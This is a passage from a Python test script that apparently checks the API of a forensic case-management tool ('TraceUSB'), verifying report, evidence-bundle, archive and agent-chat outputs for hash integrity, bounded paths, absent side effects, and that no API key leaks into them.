        web_event_timeline = json.loads(web_event_timeline_body.decode("utf-8"))
        web_log_analysis_pre_graph = json.loads(
            web_log_analysis_pre_graph_body.decode("utf-8")
        )
        web_log_analysis_pre_tasks = json.loads(
            web_log_analysis_pre_tasks_body.decode("utf-8")
        )
        web_log_analysis_pre_commands = json.loads(
            web_log_analysis_pre_commands_body.decode("utf-8")
        )
        web_log_analysis_post_graph = json.loads(
            web_log_analysis_post_graph_body.decode("utf-8")
        )
        web_log_analysis_post_tasks = json.loads(
            web_log_analysis_post_tasks_body.decode("utf-8")
        )
        web_log_analysis_post_commands = json.loads(
            web_log_analysis_post_commands_body.decode("utf-8")
        )
        linux_process_import = json.loads(linux_process_import_body.decode("utf-8"))
        linux_network_import = json.loads(linux_network_import_body.decode("utf-8"))
        linux_cron_import = json.loads(linux_cron_import_body.decode("utf-8"))
        linux_systemd_import = json.loads(linux_systemd_import_body.decode("utf-8"))
        linux_triage_preview = json.loads(linux_triage_preview_body.decode("utf-8"))
        linux_triage_commit = json.loads(linux_triage_commit_body.decode("utf-8"))
        linux_event_timeline = json.loads(linux_event_timeline_body.decode("utf-8"))
        linux_triage_pre_graph = json.loads(
            linux_triage_pre_graph_body.decode("utf-8")
        )
        linux_triage_pre_tasks = json.loads(
            linux_triage_pre_tasks_body.decode("utf-8")
        )
        linux_triage_pre_commands = json.loads(
            linux_triage_pre_commands_body.decode("utf-8")
        )
        linux_triage_post_graph = json.loads(
            linux_triage_post_graph_body.decode("utf-8")
        )
        linux_triage_post_tasks = json.loads(
            linux_triage_post_tasks_body.decode("utf-8")
        )
        linux_triage_post_commands = json.loads(
            linux_triage_post_commands_body.decode("utf-8")
        )
        quick_triage = json.loads(quick_triage_body.decode("utf-8"))
        triage_correlation_graph = json.loads(
            triage_correlation_graph_body.decode("utf-8")
        )
        triage_correlation_repeat = json.loads(
            triage_correlation_repeat_body.decode("utf-8")
        )
        traceability = json.loads(traceability_body.decode("utf-8"))
        traceability_repeat = json.loads(traceability_repeat_body.decode("utf-8"))
        timeline = json.loads(timeline_body.decode("utf-8"))
        timeline_repeat = json.loads(timeline_repeat_body.decode("utf-8"))
        final_draft = json.loads(final_draft_body.decode("utf-8"))
        final_draft_brief = json.loads(final_draft_brief_body.decode("utf-8"))
        final_draft_docx = json.loads(final_draft_docx_body.decode("utf-8"))
        final_draft_docx_brief = json.loads(
            final_draft_docx_brief_body.decode("utf-8")
        )
        final_draft_pdf = json.loads(final_draft_pdf_body.decode("utf-8"))
        final_draft_pdf_brief = json.loads(
            final_draft_pdf_brief_body.decode("utf-8")
        )
        audit_export = json.loads(audit_export_body.decode("utf-8"))
        evidence_bundle = json.loads(evidence_bundle_body.decode("utf-8"))
        evidence_bundle_pre_graph = json.loads(
            evidence_bundle_pre_graph_body.decode("utf-8")
        )
        evidence_bundle_pre_tasks = json.loads(
            evidence_bundle_pre_tasks_body.decode("utf-8")
        )
        evidence_bundle_pre_commands = json.loads(
            evidence_bundle_pre_commands_body.decode("utf-8")
        )
        evidence_bundle_post_graph = json.loads(
            evidence_bundle_post_graph_body.decode("utf-8")
        )
        evidence_bundle_post_tasks = json.loads(
            evidence_bundle_post_tasks_body.decode("utf-8")
        )
        evidence_bundle_post_commands = json.loads(
            evidence_bundle_post_commands_body.decode("utf-8")
        )
        evidence_bundle_history_pre_evidence = json.loads(
            evidence_bundle_history_pre_evidence_body.decode("utf-8")
        )
        evidence_bundle_history_pre_audit = json.loads(
            evidence_bundle_history_pre_audit_body.decode("utf-8")
        )
        evidence_bundle_history_post_graph = json.loads(
            evidence_bundle_history_post_graph_body.decode("utf-8")
        )
        evidence_bundle_history_post_tasks = json.loads(
            evidence_bundle_history_post_tasks_body.decode("utf-8")
        )
        evidence_bundle_history_post_commands = json.loads(
            evidence_bundle_history_post_commands_body.decode("utf-8")
        )
        evidence_bundle_history_post_evidence = json.loads(
            evidence_bundle_history_post_evidence_body.decode("utf-8")
        )
        evidence_bundle_history_post_audit = json.loads(
            evidence_bundle_history_post_audit_body.decode("utf-8")
        )
        case_archive = case_archive_probe
        case_archive_post_graph = json.loads(
            case_archive_post_graph_body.decode("utf-8")
        )
        case_archive_post_tasks = json.loads(
            case_archive_post_tasks_body.decode("utf-8")
        )
        case_archive_post_commands = json.loads(
            case_archive_post_commands_body.decode("utf-8")
        )
        case_archive_list_post_graph = json.loads(
            case_archive_list_post_graph_body.decode("utf-8")
        )
        case_archive_list_post_tasks = json.loads(
            case_archive_list_post_tasks_body.decode("utf-8")
        )
        case_archive_list_post_commands = json.loads(
            case_archive_list_post_commands_body.decode("utf-8")
        )
        investigation_review = json.loads(investigation_review_body.decode("utf-8"))
        investigation_review_consumer = json.loads(
            investigation_review_consumer_body.decode("utf-8")
        )
        investigation_review_consumer_pre_audit = json.loads(
            investigation_review_consumer_pre_audit_body.decode("utf-8")
        )
        investigation_review_consumer_post_audit = json.loads(
            investigation_review_consumer_post_audit_body.decode("utf-8")
        )
        investigation_review_pre_graph = json.loads(
            investigation_review_pre_graph_body.decode("utf-8")
        )
        investigation_review_pre_tasks = json.loads(
            investigation_review_pre_tasks_body.decode("utf-8")
        )
        investigation_review_pre_commands = json.loads(
            investigation_review_pre_commands_body.decode("utf-8")
        )
        investigation_review_post_graph = json.loads(
            investigation_review_post_graph_body.decode("utf-8")
        )
        investigation_review_post_tasks = json.loads(
            investigation_review_post_tasks_body.decode("utf-8")
        )
        investigation_review_post_commands = json.loads(
            investigation_review_post_commands_body.decode("utf-8")
        )
        command = json.loads(command_body.decode("utf-8"))
        artifact_stdout = json.loads(artifact_stdout_body.decode("utf-8"))
        artifact_stderr = json.loads(artifact_stderr_body.decode("utf-8"))
        artifact_command_evidence = json.loads(
            artifact_command_evidence_body.decode("utf-8")
        )
        artifact_evidence = json.loads(artifact_evidence_body.decode("utf-8"))
        artifact_bounded_first = json.loads(
            artifact_bounded_first_body.decode("utf-8")
        )
        artifact_bounded_second = json.loads(
            artifact_bounded_second_body.decode("utf-8")
        )
        artifact_binary = json.loads(artifact_binary_body.decode("utf-8"))
        artifact_pre_graph = json.loads(artifact_pre_graph_body.decode("utf-8"))
        artifact_pre_tasks = json.loads(artifact_pre_tasks_body.decode("utf-8"))
        artifact_pre_audit = json.loads(artifact_pre_audit_body.decode("utf-8"))
        artifact_post_graph = json.loads(artifact_post_graph_body.decode("utf-8"))
        artifact_post_tasks = json.loads(artifact_post_tasks_body.decode("utf-8"))
        artifact_post_audit = json.loads(artifact_post_audit_body.decode("utf-8"))
        case_read = json.loads(case_read_body.decode("utf-8"))
        case_status = json.loads(case_status_body.decode("utf-8"))
        graph_read = json.loads(graph_read_body.decode("utf-8"))
        evidence_read = json.loads(evidence_read_body.decode("utf-8"))
        tasks_read = json.loads(tasks_read_body.decode("utf-8"))
        commands_read = json.loads(commands_read_body.decode("utf-8"))
        audit_read = json.loads(audit_read_body.decode("utf-8"))
        final_delivery_list_text = final_delivery_body.decode("utf-8", errors="replace")
        final_delivery_authority = final_delivery.get("current_claim_authority") or {}
        final_delivery_authority_digest = str(
            final_delivery_authority.get("digest_sha256", "")
        )
        final_delivery_verified_downloads = {
            report_id: body
            for report_id, (status, body) in final_delivery_downloads.items()
            if status == 200
        }
        final_delivery_download_bytes_hash_parity = bool(
            final_delivery_verified_artifacts
        ) and all(
            report_id in final_delivery_verified_downloads
            and len(final_delivery_verified_downloads[report_id]) == int(item.get("size", -1))
            and hashlib.sha256(final_delivery_verified_downloads[report_id]).hexdigest()
            == str(item.get("sha256", "")).lower()
            for item in final_delivery_verified_artifacts
            for report_id in [str(item.get("report_id", ""))]
        )
        final_delivery_contract_valid = (
            final_delivery_status == 200
            and final_delivery.get("schema_version")
            == "traceusb.final_report_delivery.v1"
            and final_delivery.get("case_id") == args.case_id
            and final_delivery.get("status") == "verified"
            and final_delivery_authority.get("available") is True
            and len(final_delivery_authority_digest) == 64
            and len(final_delivery_verified_artifacts) >= 3
            and len(final_delivery_verified_artifacts)
            == int((final_delivery.get("summary") or {}).get("verified_count", -1))
            and all(
                item.get("can_download") is True
                and item.get("status") == "verified"
                and item.get("authority", {}).get("digest_sha256")
                == final_delivery_authority_digest
                and item.get("format") in {"markdown", "docx", "pdf"}
                and item.get("variant") in {"full", "brief"}
                for item in final_delivery_verified_artifacts
            )
        )
        final_delivery_secret_value = os.environ.get("MiniMax_API_KEY", "")
        final_delivery_no_raw_path_secret = all(
            marker not in final_delivery_list_text
            for marker in (
                "abs_path",
                "case_dir_abs",
                "stdout_abs_path",
                "stderr_abs_path",
                "MiniMax_API_KEY",
                "## Incident Overview",
            )
        ) and str(home.resolve()) not in final_delivery_list_text and (
            not final_delivery_secret_value
            or final_delivery_secret_value not in final_delivery_list_text
        )
        final_delivery_side_effects_false = (
            final_delivery.get("side_effects")
            and all(
                value is False
                for value in final_delivery["side_effects"].values()
            )
        )
        final_delivery_no_side_effect = (
            final_delivery_post_graph_status == 200
            and final_delivery_post_tasks_status == 200
            and final_delivery_post_commands_status == 200
            and final_delivery_post_audit_status == 200
            and final_delivery_pre_graph_body == final_delivery_post_graph_body
            and final_delivery_pre_tasks_body == final_delivery_post_tasks_body
            and final_delivery_pre_commands_body == final_delivery_post_commands_body
            and final_delivery_pre_audit_body == final_delivery_post_audit_body
            and final_delivery_pre_case_db_signature
            == final_delivery_post_case_db_signature
            and final_delivery_pre_audit_log_signature
            == final_delivery_post_audit_log_signature
            and final_delivery_side_effects_false
        )
        agent_chat_tool_calls = agent_chat.get("tool_calls", [])
        agent_chat_tool_names = [
            str(item.get("tool_name", "")) for item in agent_chat_tool_calls
        ]
        agent_chat_turn_artifact = agent_chat.get("turn_artifact") or {}
        agent_chat_turn_artifact_path = home / str(
            agent_chat_turn_artifact.get("rel_path", "")
        )
        agent_chat_turn_artifact_exists = agent_chat_turn_artifact_path.is_file()
        agent_chat_text_for_secret_scan = agent_chat_body.decode(
            "utf-8", errors="ignore"
        )
        if agent_chat_turn_artifact_exists:
            agent_chat_text_for_secret_scan += "\n" + agent_chat_turn_artifact_path.read_text(
                encoding="utf-8",
                errors="ignore",
            )
        agent_chat_secret_value = os.environ.get("MiniMax_API_KEY", "")
        agent_chat_turn_id = str(agent_chat.get("turn_id", ""))
        agent_chat_turn_id_present = agent_chat_turn_id.startswith("AGTURN-")
        agent_chat_plan_present = bool(agent_chat.get("plan"))
        agent_chat_tool_call_count = len(agent_chat_tool_calls)
        agent_chat_scenario_load_called = "scenario_load" in agent_chat_tool_names
        agent_chat_notebook_summary_called = "notebook_summary" in agent_chat_tool_names
        agent_chat_evidence_refs_present = bool(agent_chat.get("evidence_refs"))
        agent_chat_evidence_refs_contract_valid = (
            (
                agent_chat_runtime["async"]
                and agent_chat.get("evidence_refs", []) == []
            )
            or (
                not agent_chat_runtime["async"]
                and agent_chat_evidence_refs_present
            )
        )
        agent_chat_artifact_refs = agent_chat.get("artifact_refs", [])
        agent_chat_artifact_refs_bounded = (
            len(agent_chat_artifact_refs) <= 20
            and (bool(agent_chat_artifact_refs) or agent_chat_runtime["async"])
            and all(
                rel_path_under_case(home, args.case_id, str(item.get("rel_path", "")))
                for item in agent_chat_artifact_refs
            )
            and rel_path_under_case(
                home,
                args.case_id,
                str(agent_chat_turn_artifact.get("rel_path", "")),
            )
        )
        agent_chat_advisory_not_confirmed = (
            agent_chat.get("advisory") is True
            and agent_chat.get("confirmed_fact") is False
        )
        agent_chat_graph_hypothesis_refs_valid = all(
            type(item.get("graph_refs")) is dict
            and str(item["graph_refs"].get("node_id", "")).startswith("AGH-CLAIM-")
            and bool(item["graph_refs"].get("edge_ids"))
            and all(
                str(edge_id).startswith("AGH-EDGE-")
                for edge_id in item["graph_refs"]["edge_ids"]
            )
            and item["graph_refs"].get("classification") == "hypothesis"
            and item["graph_refs"].get("advisory") is True
            and item["graph_refs"].get("confirmed_fact") is False
            for item in agent_chat_tool_calls
            if item.get("tool_name") == "graph_hypothesis_commit"
            and item.get("status") == "completed"
        )
        agent_chat_bundle_calls = [
            item
            for item in agent_chat_tool_calls
            if item.get("tool_name") == "case_evidence_bundle_generate"
        ]
        agent_chat_bundle_artifact_refs = (
            agent_chat_bundle_calls[0].get("artifact_refs", [])
            if len(agent_chat_bundle_calls) == 1
            else []
        )
        agent_chat_bundle_expected_kinds = [
            "case_evidence_bundle_manifest_json",
            "case_evidence_bundle_manifest_md",
            "case_evidence_bundle_zip",
        ]
        agent_chat_case_evidence_bundle_called = (
            agent_chat_tool_names == ["case_evidence_bundle_generate"]
        )
        agent_chat_case_evidence_bundle_artifacts_exact = bool(
            len(agent_chat_bundle_calls) == 1
            and agent_chat_bundle_calls[0].get("status") == "completed"
            and agent_chat_bundle_calls[0].get("evidence_refs", []) == []
            and len(agent_chat_bundle_calls[0].get("audit_refs", [])) == 1
            and [
                item.get("kind")
                for item in agent_chat_bundle_artifact_refs
                if type(item) is dict
            ]
            == agent_chat_bundle_expected_kinds
            and agent_chat_bundle_artifact_refs == agent_chat_artifact_refs
            and all(
                type(item) is dict
                and rel_path_under_case_subdir(
                    home,
                    args.case_id,
                    str(item.get("rel_path", "")),
                    "exports/bundles",
                )
                and len(str(item.get("sha256", ""))) == 64
                and (home / str(item.get("rel_path", ""))).is_file()
                and hashlib.sha256(
                    (home / str(item.get("rel_path", ""))).read_bytes()
                ).hexdigest()
                == item.get("sha256")
                for item in agent_chat_bundle_artifact_refs
            )
        )
        agent_chat_case_evidence_bundle_no_fact_side_effects = bool(
            notebook_post_graph == request_pack_pre_graph
            and notebook_post_tasks == request_pack_pre_tasks
            and agent_chat_pre_commands == request_pack_pre_commands
        )
        agent_chat_case_evidence_bundle_contract_valid = bool(
            not agent_chat_runtime["async"]
            or (
                agent_chat_case_evidence_bundle_called
                and agent_chat_case_evidence_bundle_artifacts_exact
                and agent_chat_case_evidence_bundle_no_fact_side_effects
            )
        )
        agent_chat_no_key_leak = (
            "MiniMax_API_KEY" not in agent_chat_text_for_secret_scan
            and (
                not agent_chat_secret_value
                or agent_chat_secret_value not in agent_chat_text_for_secret_scan
            )
        )
        agent_chat_no_command_execution = (
            agent_chat.get("side_effects", {}).get("executes_commands") is False
            and all(
                item.get("tool_name")
                not in {"ai_direct_command", "windows_command_execute"}
                for item in agent_chat_tool_calls
            )
        )
        agent_chat_audit_ids = {
            str(item.get("audit_id") or "") for item in audit_read["audit_events"]
        }
        agent_chat_audit_present = (
            any(
                item.get("action_type") == "agent.chat.turn"
                and item.get("details", {}).get("turn_id") == agent_chat_turn_id
                for item in audit_read["audit_events"]
            )
            if not agent_chat_runtime["async"]
            else bool(agent_chat.get("audit_refs"))
            and all(
                str(audit_id) in agent_chat_audit_ids
                for audit_id in agent_chat.get("audit_refs", [])
            )
        )
        agent_chat_runtime_contract_valid = (
            not agent_chat_runtime["async"]
            or (
                agent_chat_runtime["terminal_status"] == "completed"
                and agent_chat_runtime["poll_count"] >= 1
                and agent_chat_runtime["terminal_artifact_sha256_valid"]
                and agent_chat_runtime["runtime_switch_safe"]
                and agent_chat_case_evidence_bundle_contract_valid
            )
        )
        agent_run_history_items = agent_run_history.get("runs", [])
        agent_run_history_current = [
            item
            for item in agent_run_history_items
            if type(item) is dict
            and item.get("run_id") == agent_chat_runtime["run_id"]
        ]
        agent_run_history_schema_valid = bool(
            agent_run_history_status == 200
            and agent_run_history.get("schema_version")
            == "traceusb.agent_run_history.v1"
            and agent_run_history.get("case_id") == args.case_id
            and type(agent_run_history.get("total")) is int
            and type(agent_run_history.get("returned")) is int
            and type(agent_run_history_items) is list
            and agent_run_history.get("history_integrity_status") == "pass"
            and agent_run_history.get("invalid_count") == 0
        )
        agent_run_history_current_visible = bool(
            not agent_chat_runtime["async"] or len(agent_run_history_current) == 1
        )
        agent_run_history_terminal_result_available = bool(
            not agent_chat_runtime["async"]
            or (
                len(agent_run_history_current) == 1
                and agent_run_history_current[0].get("terminal") is True
                and agent_run_history_current[0].get("result_status") == "available"
                and agent_run_history_current[0].get("result", {}).get("turn_id")
                == agent_chat_turn_id
            )
        )
        agent_run_history_text_for_secret_scan = agent_run_history_body.decode(
            "utf-8", errors="replace"
        )
        agent_run_history_no_key_leak = bool(
            "MiniMax_API_KEY" not in agent_run_history_text_for_secret_scan
            and (
                not agent_chat_secret_value
                or agent_chat_secret_value not in agent_run_history_text_for_secret_scan
            )
        )
        agent_run_history_no_side_effect = bool(
            agent_history_db_mtime_after == agent_history_db_mtime_before
        )
        staged_attachment_id = str(staged_attachment.get("attachment_id", ""))
        staged_attachment_items = staged_attachment_list.get("attachments", [])
        staged_attachment_api_contract_valid = bool(
            staged_attachment_id.startswith("ATT-")
            and staged_attachment.get("status") == "staged"
            and staged_attachment.get("evidence_id") == ""
            and len(staged_attachment_items) == 1
            and staged_attachment_items[0].get("attachment_id")
            == staged_attachment_id
            and staged_attachment_items[0].get("status") == "staged"
            and "staged_abs_path"
            not in staged_attachment_body.decode("utf-8", errors="replace")
            and "staged_abs_path"
            not in staged_attachment_list_body.decode("utf-8", errors="replace")
        )
        final_draft_audit_present = any(
            item.get("action_type") == "report.final_draft.saved"
            for item in audit_read["audit_events"]
        )
        final_draft_docx_audit_present = any(
            item.get("action_type") == "report.final_draft_docx.saved"
            for item in audit_read["audit_events"]
        )
        final_draft_pdf_audit_present = any(
            item.get("action_type") == "report.final_draft_pdf.saved"
            for item in audit_read["audit_events"]
        )
        audit_export_audit_present = any(
            item.get("action_type") == "audit.export.saved"
            for item in audit_read["audit_events"]
        )
        evidence_bundle_audit_present = (
            evidence_bundle.get("audit", {}).get("action_type") == "export.bundle.saved"
            and any(
                item.get("action_type") == "export.bundle.saved"
                and item.get("details", {}).get("bundle_id")
                == evidence_bundle.get("bundle_id")
                for item in audit_read["audit_events"]
            )
        )
        evidence_bundle_manifest_json_path = home / str(
            evidence_bundle.get("manifest_json_rel_path", "")
        )
        evidence_bundle_manifest_md_path = home / str(
            evidence_bundle.get("manifest_md_rel_path", "")
        )
        evidence_bundle_zip_path = home / str(evidence_bundle.get("zip_rel_path", ""))
        evidence_bundle_manifest_json_exists = (
            evidence_bundle_manifest_json_path.is_file()
        )
        evidence_bundle_manifest_md_exists = evidence_bundle_manifest_md_path.is_file()
        evidence_bundle_zip_exists = evidence_bundle_zip_path.is_file()
        evidence_bundle_manifest = (
            json.loads(evidence_bundle_manifest_json_path.read_text(encoding="utf-8"))
            if evidence_bundle_manifest_json_exists
            else {}
        )
        evidence_bundle_items = evidence_bundle_manifest.get("items", [])
        evidence_bundle_zip_names: set[str] = set()
        if evidence_bundle_zip_exists:
            with zipfile.ZipFile(evidence_bundle_zip_path) as archive:
                evidence_bundle_zip_names = set(archive.namelist())
        web_log_analysis_artifact_rel_path_for_bundle = str(
            (web_log_analysis_commit.get("artifact") or {}).get("rel_path", "")
        )
        evidence_bundle_contains_final_report = any(
            item.get("source_rel_path") == final_draft.get("rel_path")
            and item.get("bundle_rel_path") in evidence_bundle_zip_names
            for item in evidence_bundle_items
        )
        evidence_bundle_contains_audit_export = any(
            item.get("source_rel_path") == audit_export.get("json_rel_path")
            and item.get("bundle_rel_path") in evidence_bundle_zip_names
            for item in evidence_bundle_items
        )
        evidence_bundle_contains_derived_artifact = any(
            item.get("source_rel_path") == web_log_analysis_artifact_rel_path_for_bundle
            and item.get("bundle_rel_path") in evidence_bundle_zip_names
            for item in evidence_bundle_items
        )
        evidence_bundle_items_have_sha256 = bool(evidence_bundle_items) and all(
            len(str(item.get("sha256", ""))) == 64 for item in evidence_bundle_items
        )
        evidence_bundle_manifest_only_raw_evidence = any(
            item.get("category") == "raw_evidence"
            and item.get("inclusion") == "manifest_only"
            and web_log_import.get("evidence_id") in item.get("evidence_ids", [])
            for item in evidence_bundle_items
        )
        evidence_bundle_rel_under_exports = (
            rel_path_under_case_subdir(
                home,
                args.case_id,
                evidence_bundle.get("manifest_json_rel_path", ""),
                "exports/bundles",
            )
            and rel_path_under_case_subdir(
                home,
                args.case_id,
                evidence_bundle.get("manifest_md_rel_path", ""),
                "exports/bundles",
            )
            and rel_path_under_case_subdir(
                home,
                args.case_id,
                evidence_bundle.get("zip_rel_path", ""),
                "exports/bundles",
            )
        )
        evidence_bundle_text_for_secret_scan = (
            evidence_bundle_body.decode("utf-8", errors="ignore")
            + "\n"
            + (
                evidence_bundle_manifest_json_path.read_text(encoding="utf-8")
                if evidence_bundle_manifest_json_exists
                else ""
            )
            + "\n"
            + "\n".join(sorted(evidence_bundle_zip_names))
        )
        evidence_bundle_secret_value = os.environ.get("MiniMax_API_KEY", "")
        evidence_bundle_no_credential_leak = (
            "MiniMax_API_KEY" not in evidence_bundle_text_for_secret_scan
            and (
                not evidence_bundle_secret_value
                or evidence_bundle_secret_value
                not in evidence_bundle_text_for_secret_scan
            )
        )
        evidence_bundle_no_graph_task_command_side_effect = (
            evidence_bundle_pre_graph_status == 200
            and evidence_bundle_pre_tasks_status == 200
            and evidence_bundle_pre_commands_status == 200
            and evidence_bundle_post_graph_status == 200
            and evidence_bundle_post_tasks_status == 200
            and evidence_bundle_post_commands_status == 200
            and evidence_bundle_pre_graph == evidence_bundle_post_graph
            and evidence_bundle_pre_tasks == evidence_bundle_post_tasks
            and evidence_bundle_pre_commands == evidence_bundle_post_commands
        )
        evidence_bundle_history_manifest_json = (
            json.loads(evidence_bundle_history_manifest_json_body.decode("utf-8"))
            if evidence_bundle_history_manifest_json_download_status == 200
            else {}
        )
        evidence_bundle_history_has_export = (
            evidence_bundle_history_status == 200
            and evidence_bundle_history_bundle_id
            == str(evidence_bundle.get("bundle_id", ""))
            and evidence_bundle_history_probe.get("returned_count", 0) >= 1
        )
        evidence_bundle_history_ready = (
            evidence_bundle_history_first.get("status") == "ready"
            and evidence_bundle_history_first.get("audit_id")
            == evidence_bundle.get("audit", {}).get("audit_id")
            and evidence_bundle_history_first.get("manifest_json_sha256")
            == evidence_bundle.get("manifest_json_sha256")
            and evidence_bundle_history_first.get("manifest_md_sha256")
            == evidence_bundle.get("manifest_md_sha256")
            and evidence_bundle_history_first.get("zip_sha256")
            == evidence_bundle.get("zip_sha256")
            and bool(evidence_bundle_history_probe.get("side_effects"))
            and all(
                value is False
                for value in evidence_bundle_history_probe.get(
                    "side_effects",
                    {},
                ).values()
            )
        )
        evidence_bundle_history_zip_sha256_matches_export = (
            hashlib.sha256(evidence_bundle_history_zip_body).hexdigest()
            == evidence_bundle.get("zip_sha256")
        )
        evidence_bundle_history_manifest_readable = (
            evidence_bundle_history_manifest_json.get("bundle_id")
            == evidence_bundle.get("bundle_id")
            and b"# TraceUSB Case Evidence Bundle"
            in evidence_bundle_history_manifest_md_body
        )
        evidence_bundle_history_path_bounded = (
            rel_path_under_case_subdir(
                home,
                args.case_id,
                evidence_bundle_history_probe.get("bundle_root_rel_path", ""),
                "exports/bundles",
            )
            and all(
                rel_path_under_case_subdir(
                    home,
                    args.case_id,
                    evidence_bundle_history_first.get(key, ""),
                    "exports/bundles",
                )
                for key in (
                    "manifest_json_rel_path",
                    "manifest_md_rel_path",
                    "zip_rel_path",
                )
            )
            and "abs_path" not in evidence_bundle_history_body.decode(
                "utf-8",
                errors="replace",
            )
        )
        evidence_bundle_history_no_side_effect = (
            evidence_bundle_history_pre_evidence_status == 200
            and evidence_bundle_history_pre_audit_status == 200
            and evidence_bundle_history_post_graph_status == 200
            and evidence_bundle_history_post_tasks_status == 200
            and evidence_bundle_history_post_commands_status == 200
            and evidence_bundle_history_post_evidence_status == 200
            and evidence_bundle_history_post_audit_status == 200
            and evidence_bundle_history_post_graph == evidence_bundle_post_graph
            and evidence_bundle_history_post_tasks == evidence_bundle_post_tasks
            and evidence_bundle_history_post_commands
            == evidence_bundle_post_commands
            and evidence_bundle_history_post_evidence
            == evidence_bundle_history_pre_evidence
            and evidence_bundle_history_post_audit
            == evidence_bundle_history_pre_audit
        )
        case_archive_manifest_json_path = home / str(
            case_archive.get("manifest_json_rel_path", "")
        )
        case_archive_manifest_md_path = home / str(
            case_archive.get("manifest_md_rel_path", "")
        )
        case_archive_zip_path = home / str(case_archive.get("zip_rel_path", ""))
        case_archive_manifest_json_exists = case_archive_manifest_json_path.is_file()
        case_archive_manifest_md_exists = case_archive_manifest_md_path.is_file()
        case_archive_zip_exists = case_archive_zip_path.is_file()
        case_archive_zip_names: set[str] = set()
        if case_archive_zip_exists:
            with zipfile.ZipFile(case_archive_zip_path) as archive:
                case_archive_zip_names = set(archive.namelist())
        case_archive_contains_case_db = (
            f"case/{args.case_id}/case.db" in case_archive_zip_names
        )
        case_archive_contains_raw_evidence = any(
            name.startswith(f"case/{args.case_id}/evidence/raw/")
            for name in case_archive_zip_names
        )
        case_archive_contains_command_output = any(
            name.startswith(f"case/{args.case_id}/evidence/commands/")
            for name in case_archive_zip_names
        )
        case_archive_no_config_or_env = not any(
            name.lower().startswith("config/")
            or name.lower().endswith(".env")
            or name.lower().endswith("local.env")
            or name.lower() == f"case/{args.case_id.lower()}/config/local.env"
            for name in case_archive_zip_names
        )
        case_archive_audit_present = (
            case_archive.get("audit", {}).get("action_type")
            == "case.archive.exported"
            and any(
                item.get("action_type") == "case.archive.exported"
                and item.get("details", {}).get("archive_id")
                == case_archive.get("archive_id")
                for item in audit_read["audit_events"]
            )
        )
        case_archive_no_llm_call = (
            case_archive.get("side_effects", {}).get("calls_llm") is False
        )
        case_archive_no_command_execution = (
            case_archive.get("side_effects", {}).get("executes_commands") is False
            and case_archive_post_commands == evidence_bundle_post_commands
        )
        case_archive_no_graph_task_command_side_effect = (
            case_archive_post_graph_status == 200
            and case_archive_post_tasks_status == 200
            and case_archive_post_commands_status == 200
            and case_archive_post_graph == evidence_bundle_post_graph
            and case_archive_post_tasks == evidence_bundle_post_tasks
            and case_archive_post_commands == evidence_bundle_post_commands
            and case_archive.get("side_effects", {}).get("writes_graph") is False
            and case_archive.get("side_effects", {}).get("writes_tasks") is False
            and case_archive.get("side_effects", {}).get("writes_command") is False
        )
        case_archive_list_manifest_json = (
            json.loads(case_archive_list_manifest_json_body.decode("utf-8"))
            if case_archive_list_manifest_json_download_status == 200
            else {}
        )
        case_archive_list_has_entry = (
            case_archive_list_status == 200
            and case_archive_list_archive_id == str(case_archive.get("archive_id", ""))
        )
        case_archive_list_sha256_present = (
            str(case_archive_list_first.get("zip_sha256", ""))
            == str(case_archive.get("zip_sha256", ""))
            and len(str(case_archive_list_first.get("zip_sha256", ""))) == 64
        )
        case_archive_list_file_count_present = (
            int(case_archive_list_first.get("file_count", 0) or 0) > 0
        )
        case_archive_list_zip_sha256_matches_export = (
            hashlib.sha256(case_archive_list_zip_body).hexdigest()
            == str(case_archive.get("zip_sha256", ""))
        )
        case_archive_list_manifest_readable = (
            case_archive_list_manifest_json.get("archive_id")
            == case_archive.get("archive_id")
            and b"# TraceUSB Case Archive" in case_archive_list_manifest_md_body
        )
        case_archive_list_no_side_effect = (
            case_archive_list_post_graph_status == 200
            and case_archive_list_post_tasks_status == 200
            and case_archive_list_post_commands_status == 200
            and case_archive_list_post_graph == case_archive_post_graph
            and case_archive_list_post_tasks == case_archive_post_tasks
            and case_archive_list_post_commands == case_archive_post_commands
            and case_archive_list_probe.get("side_effects", {}).get("writes_files")
            is False
        )
        case_archive_list_path_bounded = (
            str(case_archive_list_first.get("zip_rel_path", "")).startswith(
                f"exports/case-archives/{args.case_id}/"
            )
            and str(case_archive_list_first.get("manifest_json_rel_path", "")).startswith(
                f"exports/case-archives/{args.case_id}/"
            )
            and str(case_archive_list_first.get("manifest_md_rel_path", "")).startswith(
                f"exports/case-archives/{args.case_id}/"
            )
        )
        investigation_review_audit_present = (
            investigation_review.get("audit", {}).get("action_type")
            == "report.review.saved"
            and any(
                item.get("action_type") == "report.review.saved"
                and item.get("details", {}).get("review_id")
                == investigation_review.get("review_id")
                for item in audit_read["audit_events"]
            )
        )
        investigation_review_json_path = home / str(
            investigation_review.get("json_rel_path", "")
        )
        investigation_review_md_path = home / str(
            investigation_review.get("md_rel_path", "")
        )
        investigation_review_json_exists = investigation_review_json_path.is_file()
        investigation_review_md_exists = investigation_review_md_path.is_file()
        investigation_review_saved = (
            json.loads(investigation_review_json_path.read_text(encoding="utf-8"))
            if investigation_review_json_exists
            else {}
        )
        investigation_review_trace_paths = investigation_review_saved.get("trace_paths", [])
        investigation_review_timeline = investigation_review_saved.get(
            "timeline_highlights", []
        )
        investigation_review_confirmed = investigation_review_saved.get(
            "confirmed_facts", []
        )
        investigation_review_hypotheses = investigation_review_saved.get(
            "hypotheses", []
        )
        investigation_review_has_graph_path = bool(investigation_review_trace_paths)
        investigation_review_has_timeline = bool(investigation_review_timeline)
        investigation_review_confirmed_hypothesis_separated = (
            bool(investigation_review_confirmed)
            and all(
                item.get("confirmed_fact") is True and item.get("advisory") is False
                for item in investigation_review_confirmed
            )
            and bool(investigation_review_hypotheses)
            and all(
                item.get("confirmed_fact") is False and item.get("advisory") is True
                for item in investigation_review_hypotheses
            )
        )
        investigation_review_items_have_evidence_id = bool(
            investigation_review_confirmed
        ) and all(item.get("evidence_ids") for item in investigation_review_confirmed)
        investigation_review_no_image_render = (
            investigation_review.get("side_effects", {}).get("renders_images") is False
            and investigation_review_saved.get("side_effects", {}).get("renders_images")
            is False
            and investigation_review_saved.get("boundary", {}).get("no_image_rendering")
            is True
        )
        investigation_review_text_for_secret_scan = (
            investigation_review_body.decode("utf-8", errors="ignore")
            + "\n"
            + (
                investigation_review_json_path.read_text(encoding="utf-8")
                if investigation_review_json_exists
                else ""
            )
            + "\n"
            + (
                investigation_review_md_path.read_text(encoding="utf-8")
                if investigation_review_md_exists
                else ""
            )
        )
        investigation_review_secret_value = os.environ.get("MiniMax_API_KEY", "")
        investigation_review_no_credential_leak = (
